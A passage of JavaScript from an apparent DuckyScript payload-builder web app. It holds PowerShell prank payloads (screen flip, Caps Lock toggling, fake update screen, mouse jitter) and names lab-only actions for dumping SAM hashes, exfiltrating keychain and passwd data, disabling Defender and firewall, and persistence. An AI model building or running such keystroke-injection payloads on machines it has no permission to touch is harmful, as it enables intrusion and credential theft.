                    generator: () => ['REM Flip Screen', 'STRING $d=Get-WmiObject -Class Win32_VideoController;$sig=\'[DllImport("user32.dll")]public static extern int EnumDisplaySettings(string d,int m,ref DEVMODE dm);[DllImport("user32.dll")]public static extern int ChangeDisplaySettings(ref DEVMODE dm,int f);[StructLayout(LayoutKind.Sequential)]public struct DEVMODE{[MarshalAs(UnmanagedType.ByValTStr,SizeConst=32)]public string n;public short v,s,d,o,f;public int c,b,pX,pY,m,p,l;public int fN,bP;public short cD;[MarshalAs(UnmanagedType.ByValTStr,SizeConst=32)]public string fM;public short lF,lP;public int pW,pH,dFl,dFr;public int dO;}\';Add-Type -MemberDefinition $sig -Name W -Namespace S;$dm=New-Object S.W+DEVMODE;$dm.dO=2;[S.W]::ChangeDisplaySettings([ref]$dm,0)', 'ENTER'],
                    display: () => `<span class="text-gray-400">Prank:</span> <span class="text-purple-400">Flip Screen</span>`
                },
                CAPS_CHAOS: {
                    name: "Caps Lock Chaos",
                    icon: "⌨️",
                    description: "Toggles Caps Lock repeatedly",
                    platform: "windows",
                    inputs: () => `
                        <label for="caps-times" class="block text-sm font-medium text-gray-400 mb-2">Number of toggles</label>
                        <input type="number" id="caps-times" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" value="50" min="1">
                    `,
                    builder: () => ({ times: $('caps-times').value }),
                    generator: (a) => ['REM Caps Lock Chaos', `STRING $w=New-Object -ComObject WScript.Shell;1..${a.times || 50}|%{$w.SendKeys("{CAPSLOCK}");Start-Sleep -Milliseconds 100}`, 'ENTER'],
                    display: (a) => `<span class="text-gray-400">Prank:</span> <span class="text-green-400">Caps ×${a.times || 50}</span>`
                },
                FAKE_UPDATE: {
                    name: "Fake Update Screen",
                    icon: "🔄",
                    description: "Opens a fake Windows update page fullscreen",
                    platform: "windows",
                    inputs: () => `<p class="text-sm text-gray-400">Opens fakeupdate.net in fullscreen to simulate a Windows update</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Fake Update Screen', 'STRING Start-Process "https://fakeupdate.net/win10ue/" -WindowStyle Maximized', 'ENTER', 'DELAY 2000', 'F11'],
                    display: () => `<span class="text-gray-400">Prank:</span> <span class="text-blue-400">Fake Update</span>`
                },
                EJECT_CD: {
                    name: "Eject CD Tray",
                    icon: "💿",
                    description: "Opens the CD/DVD drive tray",
                    platform: "windows",
                    inputs: () => `<p class="text-sm text-gray-400">Ejects the CD/DVD drive tray (if present)</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Eject CD', 'STRING $d=New-Object -ComObject Shell.Application;$d.Namespace(17).Items()|?{$_.Type -eq "CD Drive"}|%{(New-Object -ComObject Shell.Application).Namespace(17).ParseName($_.Path).InvokeVerb("Eject")}', 'ENTER'],
                    display: () => `<span class="text-gray-400">Prank:</span> <span class="text-cyan-400">Eject CD</span>`
                },
                MOUSE_JITTER: {
                    name: "Mouse Jitter",
                    icon: "🖱️",
                    description: "Makes the mouse cursor move randomly",
                    platform: "windows",
                    inputs: () => `
                        <label for="jitter-time" class="block text-sm font-medium text-gray-400 mb-2">Duration (seconds)</label>
                        <input type="number" id="jitter-time" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" value="30" min="1">
                    `,
                    builder: () => ({ time: $('jitter-time').value }),
                    generator: (a) => ['REM Mouse Jitter', `STRING Add-Type -AssemblyName System.Windows.Forms;$end=(Get-Date).AddSeconds(${a.time || 30});while((Get-Date) -lt $end){$x=[System.Windows.Forms.Cursor]::Position.X+(Get-Random -Min -10 -Max 10);$y=[System.Windows.Forms.Cursor]::Position.Y+(Get-Random -Min -10 -Max 10);[System.Windows.Forms.Cursor]::Position=New-Object System.Drawing.Point($x,$y);Start-Sleep -Milliseconds 50}`, 'ENTER'],
                    display: (a) => `<span class="text-gray-400">Prank:</span> <span class="text-orange-400">Jitter ${a.time || 30}s</span>`
                }
            }
        };

        // Helper to get action definition by type
        function getActionDefinition(type) {
            for (const group in actionDefinitions) {
                if (actionDefinitions[group][type]) return actionDefinitions[group][type];
            }
            return null;
        }

        // Populate the action dropdown with grouped options
        function populateActionSelect() {
            actionSelect.innerHTML = '';
            for (const groupName in actionDefinitions) {
                const optgroup = document.createElement('optgroup');
                optgroup.label = groupName;
                for (const type in actionDefinitions[groupName]) {
                    const def = actionDefinitions[groupName][type];
                    const option = document.createElement('option');
                    option.value = type;
                    option.textContent = `${def.icon} ${def.name}`;
                    optgroup.appendChild(option);
                }
                actionSelect.appendChild(optgroup);
            }
        }

        // Update the options panel when action selection changes
        function updateActionOptions() {
            const selectedType = actionSelect.value;
            const definition = getActionDefinition(selectedType);
            if (definition) {
                const badges = `${platformBadge(definition.platform)} ${riskBadge(getRiskLevel(selectedType, definition))}`;
                
                actionOptionsContainer.innerHTML = `
                    <div class="flex items-start justify-between gap-3 mb-4">
                        <p class="text-sm text-gray-400 leading-relaxed">${definition.description}</p>
                        <div class="flex flex-wrap gap-2 justify-end">${badges}</div>
                    </div>
                    ${definition.inputs()}
                `;
                
                // Handle custom key input toggle
                if (selectedType === 'PRESS_KEYS') {
                    const mainKeySelect = $('main-key-select');
                    const customKeyInput = $('custom-key-input');
                    mainKeySelect.addEventListener('change', () => {
                        customKeyInput.classList.toggle('hidden', mainKeySelect.value !== 'CUSTOM');
                    });
                }
            }
        }

        // Update payload stats
        function updatePayloadStats() {
            const script = scriptOutput.value;
            const lines = script ? script.split('\n').length : 0;
            const bytes = new Blob([script]).size;
            // Estimate runtime: sum all DELAY values + 50ms per STRING char
            let estMs = 0;
            if (script) {
                script.split('\n').forEach(line => {
                    const trimmed = line.trim();
                    if (trimmed.startsWith('DELAY ')) estMs += parseInt(trimmed.split(' ')[1]) || 0;
                    else if (trimmed.startsWith('DEFAULTDELAY ')) estMs += parseInt(trimmed.split(' ')[1]) || 0;
                    else if (trimmed.startsWith('STRING ')) estMs += (trimmed.length - 7) * 50;
                    else if (trimmed.startsWith('STRINGLN ')) estMs += (trimmed.length - 9) * 50;
                    else estMs += 100; // default per-command estimate
                });
            }
            const estSec = (estMs / 1000).toFixed(1);
            $('stat-lines').textContent = `${lines} line${lines !== 1 ? 's' : ''}`;
            $('stat-size').textContent = bytes >= 1024 ? `${(bytes / 1024).toFixed(1)} KB` : `${bytes} bytes`;
            $('stat-time').textContent = `~${estSec}s est. runtime`;
            $('stat-steps').textContent = `${actionQueue.length} action${actionQueue.length !== 1 ? 's' : ''}`;
        }

        // Update line numbers in the code output
        function updateLineNumbers() {
            const lines = scriptOutput.value.split('\n');
            const lineCount = lines.length || 1;
            lineNumbers.innerHTML = Array.from({ length: lineCount }, (_, i) =>
                `<div class="leading-6">${i + 1}</div>`
            ).join('');
        }

        // Generate the final script from the action queue
        function generateScript() {
            if (advancedEditMode) {
                updateLineNumbers();
                return;
            }
            let scriptLines = [];
            let defaultDelayAction = null;
            
            // Extract default delay if present (should appear first)
            const processingQueue = actionQueue.filter(action => {
                if (action.type === 'DEFAULT_DELAY') {
                    defaultDelayAction = action;
                    return false;
                }
                return true;
            });
            
            if (defaultDelayAction) {
                const def = getActionDefinition(defaultDelayAction.type);
                scriptLines.push(...def.generator(defaultDelayAction));
            }
            
            processingQueue.forEach(action => {
                const definition = getActionDefinition(action.type);
                if (definition) {
                    const lines = definition.generator(action);
                    if (lines) scriptLines.push(...lines);
                }
            });
            
            scriptOutput.value = scriptLines.join('\n');
            updateLineNumbers();
            scriptOutput.scrollTop = scriptOutput.scrollHeight;
        }

        // Render the action queue UI
        function renderActionQueue() {
            const placeholder = $('queue-placeholder');
            
            // Remove all children except placeholder
            while (actionQueueContainer.firstChild) {
                actionQueueContainer.removeChild(actionQueueContainer.firstChild);
            }
            
            if (actionQueue.length === 0) {
                actionQueueContainer.innerHTML = `
                    <div id="queue-placeholder" class="flex flex-col items-center justify-center py-12 text-center">
                        <div class="w-16 h-16 bg-cyber-700/50 rounded-2xl flex items-center justify-center mb-4">
                            <svg class="w-8 h-8 text-gray-600" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                                <path stroke-linecap="round" stroke-linejoin="round" stroke-width="1.5" d="M19 11H5m14 0a2 2 0 012 2v6a2 2 0 01-2 2H5a2 2 0 01-2-2v-6a2 2 0 012-2m14 0V9a2 2 0 00-2-2M5 11V9a2 2 0 012-2m0 0V5a2 2 0 012-2h6a2 2 0 012 2v2M7 7h10"/>
                            </svg>
                        </div>
                        <p class="text-gray-500 text-sm font-medium">No steps yet</p>
                        <p class="text-gray-600 text-xs mt-1">Add actions to build your payload</p>
                    </div>
                `;
                stepCount.textContent = '0 steps';
                return;
            }
            
            stepCount.textContent = `${actionQueue.length} step${actionQueue.length !== 1 ? 's' : ''}`;
            
            actionQueue.forEach((action, index) => {
                const definition = getActionDefinition(action.type);
                if (!definition) return;
                
                const item = document.createElement('div');
                item.className = 'action-item flex items-center gap-3 bg-cyber-700/50 hover:bg-cyber-600/50 p-3 rounded-xl border border-cyber-600/50';
                item.dataset.id = action.id;
                
                item.innerHTML = `
                    <span class="text-gray-600 cursor-grab hover:text-gray-400 transition-colors">
                        <svg class="w-4 h-4" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                            <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M4 8h16M4 16h16"/>
                        </svg>
                    </span>
                    <span class="text-lg">${definition.icon}</span>
                    <span class="flex-grow text-sm">${definition.display(action)}</span>
                    <span class="hidden sm:inline-flex">${riskBadge(getRiskLevel(action.type, definition))}</span>
                    <button class="duplicate-btn text-gray-500 hover:text-duck-400 transition-colors p-1" data-index="${index}" title="Duplicate">
                        <svg class="w-4 h-4" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                            <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M8 16H6a2 2 0 01-2-2V6a2 2 0 012-2h8a2 2 0 012 2v2m-6 12h8a2 2 0 002-2v-8a2 2 0 00-2-2h-8a2 2 0 00-2 2v8a2 2 0 002 2z"/>
                        </svg>
                    </button>
                    <button class="delete-btn text-gray-500 hover:text-red-400 transition-colors p-1" data-index="${index}" title="Remove">
                        <svg class="w-4 h-4" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                            <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M6 18L18 6M6 6l12 12"/>
                        </svg>
                    </button>
                `;

                item.querySelector('.duplicate-btn').addEventListener('click', (e) => {
                    e.stopPropagation();
                    saveHistory();
                    const clone = { ...action, id: Date.now() + Math.random() };
                    actionQueue.splice(index + 1, 0, clone);
                    renderAndGenerate();
                    showToast('Step duplicated', 'success');
                });

                item.querySelector('.delete-btn').addEventListener('click', (e) => {
                    e.stopPropagation();
                    saveHistory();
                    actionQueue.splice(index, 1);
                    renderAndGenerate();
                    showToast('Step removed', 'info');
                });
                
                actionQueueContainer.appendChild(item);
            });
        }

        function renderAndGenerate() {
            renderActionQueue();
            generateScript();
            updatePayloadStats();
            renderValidation(validateScript(scriptOutput.value));
        }

        // Add new action to the queue
        function addAction() {
            const selectedType = actionSelect.value;
            const definition = getActionDefinition(selectedType);
            if (!definition) return;
            
            // Check for duplicate default delay
            if (selectedType === 'DEFAULT_DELAY' && actionQueue.some(a => a.type === 'DEFAULT_DELAY')) {
                showToast('Default delay already set', 'error');
                return;
            }
            
            const actionData = definition.builder();
            
            // Validate required inputs
            const noInputActions = [
                'OPEN_RUN', 'OPEN_CMD_ADMIN', 'OPEN_PS_ADMIN', 'OPEN_TERMINAL', 'DISABLE_DEFENDER',
                'OPEN_NOTEPAD', 'OPEN_TASKMGR', 'LOCK_WORKSTATION', 'WIFI_PASSWORDS', 'SYSTEM_INFO_DUMP',
                'DISABLE_FIREWALL', 'SCREENSHOT_SAVE', 'SAM_DUMP',
                'OPEN_TERMINAL_MAC', 'OPEN_SAFARI', 'SCREENSHOT_MAC', 'OPEN_SYSPREFS', 'OPEN_FINDER',
                'DISABLE_GATEKEEPER', 'EXFIL_KEYCHAIN',
                'OPEN_TERMINAL_LINUX', 'EXFIL_PASSWD', 'LINUX_SYSINFO', 'SUDO_PERSIST',
                'FLIP_SCREEN', 'FAKE_UPDATE', 'EJECT_CD',
                'WAIT_FOR_BUTTON'
            ];
            if (!noInputActions.includes(selectedType)) {
                const hasValue = Object.values(actionData).some(v => v && v.toString().trim());
                if (!hasValue) {
                    showToast('Please fill in required fields', 'error');
                    return;
                }
            }
            
            if (getRiskLevel(selectedType, definition) === 'high' && !confirm('This lab-only action can be harmful outside authorized testing. Add it anyway?')) return;
            if (advancedEditMode) setAdvancedEditMode(false);
            saveHistory();
            actionQueue.push({ id: Date.now(), type: selectedType, ...actionData });
            renderAndGenerate();
            showToast('Action added!', 'success');
        }

        // Parse imported script into action queue
        function parseScript(scriptText) {
            const lines = scriptText.split('\n').map(l => l.trim()).filter(l => l);
            const newQueue = [];
            
            lines.forEach(line => {
                const parts = line.split(' ');
                const command = parts[0].toUpperCase();
                const args = parts.slice(1).join(' ');
                
                let action = null;
                
                if (command === 'REM') {
                    action = { type: 'ADD_COMMENT', value: args };
                } else if (command === 'STRING') {
                    action = { type: 'TYPE_TEXT', value: args };
                } else if (command === 'STRINGLN') {
                    action = { type: 'STRINGLN', value: args };
                } else if (command === 'DELAY') {
                    action = { type: 'ADD_DELAY', value: parseInt(args, 10) || 1000 };
                } else if (command === 'DEFAULTDELAY' || command === 'DEFAULT_DELAY') {
                    action = { type: 'DEFAULT_DELAY', value: parseInt(args, 10) || 100 };
                } else if (command === 'REPEAT') {
                    action = { type: 'REPEAT', value: parseInt(args, 10) || 1 };
                } else if (command === 'ATTACKMODE') {
                    action = { type: 'ATTACKMODE', value: args };
                } else if (command === 'LED') {
                    action = { type: 'LED_CONTROL', value: args || 'OFF' };
                } else if (command === 'WAIT_FOR_BUTTON_PRESS') {
                    action = { type: 'WAIT_FOR_BUTTON' };
                } else if (command === 'DEFINE') {
                    const eqIdx = args.indexOf('=');
                    if (eqIdx > -1) {
                        action = { type: 'DEFINE_VAR', name: args.slice(0, eqIdx).trim(), val: args.slice(eqIdx + 1).trim() };
                    } else {
                        action = { type: 'DEFINE_VAR', name: args, val: '' };
                    }
                } else if (command === 'HOLD') {
                    action = { type: 'HOLD_RELEASE', key: args, cmd: '' };
                } else if (command === 'RELEASE') {
                    // Skip RELEASE lines (they are part of HOLD blocks)
                    action = null;
                } else {
                    // Treat as key press
                    action = { type: 'PRESS_KEYS', value: line };
                }
                
                if (action) {
                    newQueue.push({ id: Date.now() + Math.random(), ...action });
                }
            });
            
            return newQueue;
        }

        function validateScript(scriptText) {
            const issues = [];
            const lines = scriptText.split('\n');
            const seenDefaultDelay = [];
            const profile = getProfile();

            actionQueue.forEach((action, index) => {
                const definition = getActionDefinition(action.type);
                if (!definition) {
                    issues.push({ type: 'error', line: null, message: `Step ${index + 1}: Unknown builder action "${action.type}".` });
                    return;
                }
                if (definition.platform && profile.platform !== 'any' && profile.platform !== definition.platform) {
                    issues.push({ type: 'warning', line: null, message: `Step ${index + 1}: ${definition.name} targets ${definition.platform}, not ${profile.label}.` });
                }
                const risk = getRiskLevel(action.type, definition);
                if (risk === 'high') issues.push({ type: 'warning', line: null, message: `Step ${index + 1}: ${definition.name} is lab-only/high risk. Confirm authorization before use.` });
            });

            lines.forEach((rawLine, index) => {
                const lineNo = index + 1;
                const line = rawLine.trim();
                if (!line) return;
                const [commandRaw, ...rest] = line.split(/\s+/);
                const command = commandRaw.toUpperCase();
                const args = rest.join(' ');

                if (!knownCommands.has(command)) {
                    issues.push({ type: 'error', line: lineNo, message: `Unknown command "${commandRaw}".` });
                }

                if (['STRING','STRINGLN','REM','DEFINE','HOLD','RELEASE','ATTACKMODE','LED'].includes(command) && !args.trim()) {
                    issues.push({ type: command === 'REM' ? 'info' : 'warning', line: lineNo, message: `${command} has no value.` });
                }

                if (command === 'DELAY' || command === 'DEFAULT_DELAY' || command === 'DEFAULTDELAY' || command === 'REPEAT') {
                    const value = parseInt(args, 10);
                    if (!Number.isFinite(value) || value < 0) {
                        issues.push({ type: 'error', line: lineNo, message: `${command} needs a non-negative number.` });
                    }
                    if (command === 'DEFAULT_DELAY' || command === 'DEFAULTDELAY') seenDefaultDelay.push(lineNo);
                }

                if (placeholderPatterns.some(pattern => line.includes(pattern))) {
                    issues.push({ type: 'warning', line: lineNo, message: 'Replace placeholder/sample values before running this payload.' });
                }
            });

            if (seenDefaultDelay.length > 1) {
                issues.push({ type: 'warning', line: seenDefaultDelay[1], message: 'Multiple default delays found; most devices use the latest value.' });
            }

            return issues;
        }

        function renderValidation(issues) {
            const counts = issues.reduce((acc, issue) => {
                acc[issue.type] = (acc[issue.type] || 0) + 1;
                return acc;
            }, {});
            const errorCount = counts.error || 0;
            const warningCount = counts.warning || 0;
            const infoCount = counts.info || 0;

            if (issues.length === 0) {
                validationSummary.textContent = 'No issues';
                validationStatusDot.className = 'w-2.5 h-2.5 rounded-full bg-emerald-400';
                validationList.innerHTML = '<p class="text-emerald-300 text-sm">No syntax or safety issues found.</p>';
                validationPanel.classList.remove('border-red-500/40', 'border-yellow-500/40');
                validationPanel.classList.add('border-cyber-600/40');
                return;
            }

            validationSummary.textContent = `${errorCount} error${errorCount !== 1 ? 's' : ''}, ${warningCount} warning${warningCount !== 1 ? 's' : ''}, ${infoCount} note${infoCount !== 1 ? 's' : ''}`;
            validationStatusDot.className = `w-2.5 h-2.5 rounded-full ${errorCount ? 'bg-red-400' : 'bg-yellow-400'}`;
            validationPanel.classList.toggle('border-red-500/40', errorCount > 0);
            validationPanel.classList.toggle('border-yellow-500/40', errorCount === 0 && warningCount > 0);
            validationPanel.classList.toggle('border-cyber-600/40', errorCount === 0 && warningCount === 0);
            validationList.innerHTML = issues.map(issue => {
                const color = issue.type === 'error' ? 'text-red-300' : issue.type === 'warning' ? 'text-yellow-300' : 'text-blue-300';
                const icon = issue.type === 'error' ? '✖' : issue.type === 'warning' ? '⚠' : 'ℹ';
                const location = issue.line ? `Line ${issue.line}: ` : '';
                return `<div class="flex items-start gap-2 py-1 ${color}"><span class="mt-0.5">${icon}</span><span>${location}${issue.message}</span></div>`;
            }).join('');
        }

        // Show toast notification
        function showToast(message, type = 'success') {
            toastMessage.textContent = message;
            
            const iconColors = {
                success: 'bg-emerald-500/20',
                error: 'bg-red-500/20',
                info: 'bg-blue-500/20'
            };
            
            const icons = {
                success: '<path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M5 13l4 4L19 7"/>',
                error: '<path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M6 18L18 6M6 6l12 12"/>',
                info: '<path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M13 16h-1v-4h-1m1-4h.01M21 12a9 9 0 11-18 0 9 9 0 0118 0z"/>'
            };
            
            toastIcon.className = `w-8 h-8 rounded-lg flex items-center justify-center ${iconColors[type] || iconColors.success}`;
            toastIcon.innerHTML = `<svg class="w-4 h-4 text-${type === 'success' ? 'emerald' : type === 'error' ? 'red' : 'blue'}-400" fill="none" stroke="currentColor" viewBox="0 0 24 24">${icons[type] || icons.success}</svg>`;
            
            toast.classList.add('show');
            setTimeout(() => toast.classList.remove('show'), 2500);
        }

        // Search filter for actions
        const actionSearch = $('action-search');
        actionSearch.addEventListener('input', () => {
            const query = actionSearch.value.toLowerCase();
            populateActionSelect(query);
            updateActionOptions();
        });

        // Populate with optional filter
        function populateActionSelectFiltered(query) {
            actionSelect.innerHTML = '';
            let firstOption = null;
            for (const groupName in actionDefinitions) {
                const optgroup = document.createElement('optgroup');
                optgroup.label = groupName;
                let hasOptions = false;
                for (const type in actionDefinitions[groupName]) {
                    const def = actionDefinitions[groupName][type];
                    if (query && !def.name.toLowerCase().includes(query) && !groupName.toLowerCase().includes(query) && !(def.description || '').toLowerCase().includes(query)) continue;
                    const option = document.createElement('option');
                    option.value = type;
                    option.textContent = `${def.icon} ${def.name}`;
                    optgroup.appendChild(option);
                    hasOptions = true;
                    if (!firstOption) firstOption = option;
                }
                if (hasOptions) actionSelect.appendChild(optgroup);
            }
        }

        // Override populateActionSelect to support filtering
        function populateActionSelect(query = '') {
            populateActionSelectFiltered(query);
        }

        // Modal helpers
        function openModal(id) { $(id).classList.remove('hidden'); $(id).classList.add('flex'); }
        function closeModal(id) { $(id).classList.add('hidden'); $(id).classList.remove('flex'); }

        // Templates modal
        function renderTemplates() {
            const list = $('templates-list');
            list.innerHTML = payloadTemplates.map((t, i) => {
                return `
                    <div class="bg-cyber-700/50 hover:bg-cyber-600/50 rounded-xl p-4 border border-cyber-600/50 cursor-pointer transition-all hover:border-duck-500/30 template-item" data-index="${i}">
                        <div class="flex items-center justify-between gap-3 mb-2">
                            <h4 class="font-display font-semibold text-white">${t.name}</h4>
                            <div class="flex flex-wrap gap-2 justify-end">${platformBadge(t.platform)} ${riskBadge(getTemplateRisk(t))}</div>
                        </div>
                        <p class="text-sm text-gray-400">${t.description}</p>
                        <p class="text-xs text-gray-600 mt-2">${t.steps.length} steps</p>
                    </div>
                `;
            }).join('');
            list.querySelectorAll('.template-item').forEach(el => {
                el.addEventListener('click', () => {
                    const t = payloadTemplates[parseInt(el.dataset.index)];
                    if (getTemplateRisk(t) === 'high' && !confirm('This lab-only template may collect data, weaken defenses, or create persistence. Only run it on systems you own or have explicit permission to test. Load it anyway?')) return;
                    saveHistory();
                    actionQueue = t.steps.map(s => ({ id: Date.now() + Math.random(), ...s }));
                    renderAndGenerate();
                    closeModal('templates-modal');
                    showToast(`Loaded "${t.name}" template`, 'success');
                });
            });
        }

        // Saves modal
        function renderSaves() {
            const list = $('saves-list');
            const saves = getSavedScripts();
            const entries = Object.entries(saves);
            if (entries.length === 0) {
                list.innerHTML = '<p class="text-gray-500 text-sm text-center py-4">No saved scripts yet</p>';
                return;
            }
            list.innerHTML = entries.map(([name, data]) => {
                const date = new Date(data.date).toLocaleDateString('en-US', { month: 'short', day: 'numeric', hour: '2-digit', minute: '2-digit' });
                return `
                    <div class="flex items-center justify-between bg-cyber-700/50 rounded-lg p-3 border border-cyber-600/50">
                        <div class="flex-grow cursor-pointer load-save-btn" data-name="${name}">
                            <p class="text-sm font-medium text-white">${name}</p>
                            <p class="text-xs text-gray-500">${data.queue.length} steps &middot; ${date}</p>
                        </div>
                        <button class="delete-save-btn text-gray-500 hover:text-red-400 transition-colors p-1 ml-3" data-name="${name}" title="Delete">
                            <svg class="w-4 h-4" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M19 7l-.867 12.142A2 2 0 0116.138 21H7.862a2 2 0 01-1.995-1.858L5 7m5 4v6m4-6v6m1-10V4a1 1 0 00-1-1h-4a1 1 0 00-1 1v3M4 7h16"/></svg>
                        </button>
                    </div>
                `;
            }).join('');
            list.querySelectorAll('.load-save-btn').forEach(el => {
                el.addEventListener('click', () => { loadScript(el.dataset.name); closeModal('saves-modal'); });
            });
            list.querySelectorAll('.delete-save-btn').forEach(el => {
                el.addEventListener('click', () => { deleteScript(el.dataset.name); renderSaves(); showToast('Script deleted', 'info'); });
            });
        }

        // Event Listeners
        actionSelect.addEventListener('change', updateActionOptions);
        addActionBtn.addEventListener('click', addAction);
        undoBtn.addEventListener('click', undo);
        redoBtn.addEventListener('click', redo);
        profileSelect.addEventListener('change', () => renderValidation(validateScript(scriptOutput.value)));
        advancedEditBtn.addEventListener('click', () => {
            if (advancedEditMode) {
                saveHistory();
                actionQueue = parseScript(scriptOutput.value);
                setAdvancedEditMode(false);
                renderAndGenerate();
                showToast(`Synced ${actionQueue.length} steps from editor`, 'success');
            } else {
                setAdvancedEditMode(true);
                updatePayloadStats();
                renderValidation(validateScript(scriptOutput.value));
                showToast('Advanced editor unlocked', 'info');
            }
        });

        // Toolbar buttons
        $('templates-btn').addEventListener('click', () => { renderTemplates(); openModal('templates-modal'); });
        $('close-templates').addEventListener('click', () => closeModal('templates-modal'));
        $('saves-btn').addEventListener('click', () => { renderSaves(); openModal('saves-modal'); });
        $('close-saves').addEventListener('click', () => closeModal('saves-modal'));
        $('shortcuts-btn').addEventListener('click', () => openModal('shortcuts-modal'));
        $('close-shortcuts').addEventListener('click', () => closeModal('shortcuts-modal'));

        // Save current script
        $('save-current-btn').addEventListener('click', () => {
            const name = $('save-name-input').value.trim();
            if (!name) { showToast('Enter a name to save', 'error'); return; }
            if (actionQueue.length === 0) { showToast('Nothing to save', 'error'); return; }
            saveScript(name);
            $('save-name-input').value = '';
            renderSaves();
            showToast(`Saved "${name}"`, 'success');
        });

        // Close modals on backdrop click
        ['templates-modal', 'saves-modal', 'shortcuts-modal'].forEach(id => {
            $(id).addEventListener('click', (e) => { if (e.target === $(id)) closeModal(id); });
        });

        clearBtn.addEventListener('click', () => {
            if (actionQueue.length === 0) {
                showToast('Nothing to clear', 'info');
                return;
            }
            if (advancedEditMode) setAdvancedEditMode(false);
            saveHistory();
            actionQueue = [];
            renderAndGenerate();
            showToast('Script cleared', 'info');
        });

        copyBtn.addEventListener('click', () => {
            if (!scriptOutput.value) {
                showToast('Nothing to copy', 'info');
                return;
            }
            navigator.clipboard.writeText(scriptOutput.value)
                .then(() => showToast('Copied to clipboard!', 'success'))
                .catch(() => showToast('Failed to copy', 'error'));
        });

        downloadBtn.addEventListener('click', () => {
            if (!scriptOutput.value) {
                showToast('Nothing to download', 'info');
                return;
            }
            const profile = getProfile();
            const exportContent = formatExport(scriptOutput.value);
            const blob = new Blob([exportContent], { type: profile.extension === 'json' ? 'application/json' : 'text/plain' });
            const url = URL.createObjectURL(blob);
            const a = document.createElement('a');
            a.href = url;
            a.download = profile.filename;
            document.body.appendChild(a);
            a.click();
            document.body.removeChild(a);
            URL.revokeObjectURL(url);
            showToast(`Downloading ${profile.filename}`, 'success');
        });

        importBtn.addEventListener('click', () => fileInput.click());

        fileInput.addEventListener('change', (event) => {
            const file = event.target.files[0];
            if (!file) return;
            const reader = new FileReader();
            reader.onload = (e) => {
                const content = e.target.result;
                let importedQueue = null;
                try {
                    const project = JSON.parse(content);
                    if (Array.isArray(project.steps)) importedQueue = project.steps;
                } catch {}
                if (advancedEditMode) setAdvancedEditMode(false);
                saveHistory();
                actionQueue = (importedQueue || parseScript(content)).map(step => ({ id: Date.now() + Math.random(), ...step }));
                renderAndGenerate();
                showToast(`Imported ${actionQueue.length} steps`, 'success');
            };
            reader.readAsText(file);
            event.target.value = '';
        });

        // Sync scroll between line numbers and textarea
        scriptOutput.addEventListener('scroll', () => {
            lineNumbers.scrollTop = scriptOutput.scrollTop;
        });

        scriptOutput.addEventListener('input', () => {
            if (!advancedEditMode) return;
            updateLineNumbers();
            updatePayloadStats();
            renderValidation(validateScript(scriptOutput.value));
        });

        // Initialize
        populateActionSelect();
        updateActionOptions();
        renderAndGenerate();

        // Initialize SortableJS for drag-and-drop reordering
        if (window.Sortable) {
            new Sortable(actionQueueContainer, {
                animation: 200,
                ghostClass: 'sortable-ghost',
                chosenClass: 'sortable-chosen',
                handle: '.cursor-grab',
                onEnd: (evt) => {
                    saveHistory();
                    const [movedItem] = actionQueue.splice(evt.oldIndex, 1);
                    actionQueue.splice(evt.newIndex, 0, movedItem);
                    renderAndGenerate();
                }
            });
        } else {
            showToast('Drag-and-drop unavailable while SortableJS is offline', 'info');
        }

        // Keyboard shortcuts
        document.addEventListener('keydown', (e) => {
            // Ctrl+Enter: Add action
            if (e.key === 'Enter' && e.ctrlKey) {
                e.preventDefault();
                addAction();
            }
            // Ctrl+Z: Undo
            if (e.key === 'z' && e.ctrlKey && !e.shiftKey) {
                e.preventDefault();
                undo();
            }
            // Ctrl+Shift+Z: Redo
            if (e.key === 'Z' && e.ctrlKey && e.shiftKey) {
                e.preventDefault();
                redo();
            }
            // Ctrl+S: Save
            if (e.key === 's' && e.ctrlKey) {
                e.preventDefault();
                renderSaves();
                openModal('saves-modal');
                setTimeout(() => $('save-name-input').focus(), 100);
            }
            // Ctrl+T: Templates (only when not in input)
            if (e.key === 't' && e.ctrlKey && !['INPUT','TEXTAREA','SELECT'].includes(document.activeElement.tagName)) {
                e.preventDefault();
                renderTemplates();
                openModal('templates-modal');
            }
            // Ctrl+Shift+C: Copy script
            if (e.key === 'C' && e.ctrlKey && e.shiftKey) {
                e.preventDefault();
                copyBtn.click();
            }
            // Ctrl+E: Toggle advanced edit
            if (e.key === 'e' && e.ctrlKey) {
                e.preventDefault();
                advancedEditBtn.click();
            }
            // Escape: Close modals
            if (e.key === 'Escape') {
                ['templates-modal', 'saves-modal', 'shortcuts-modal'].forEach(id => closeModal(id));
            }
        });
    });
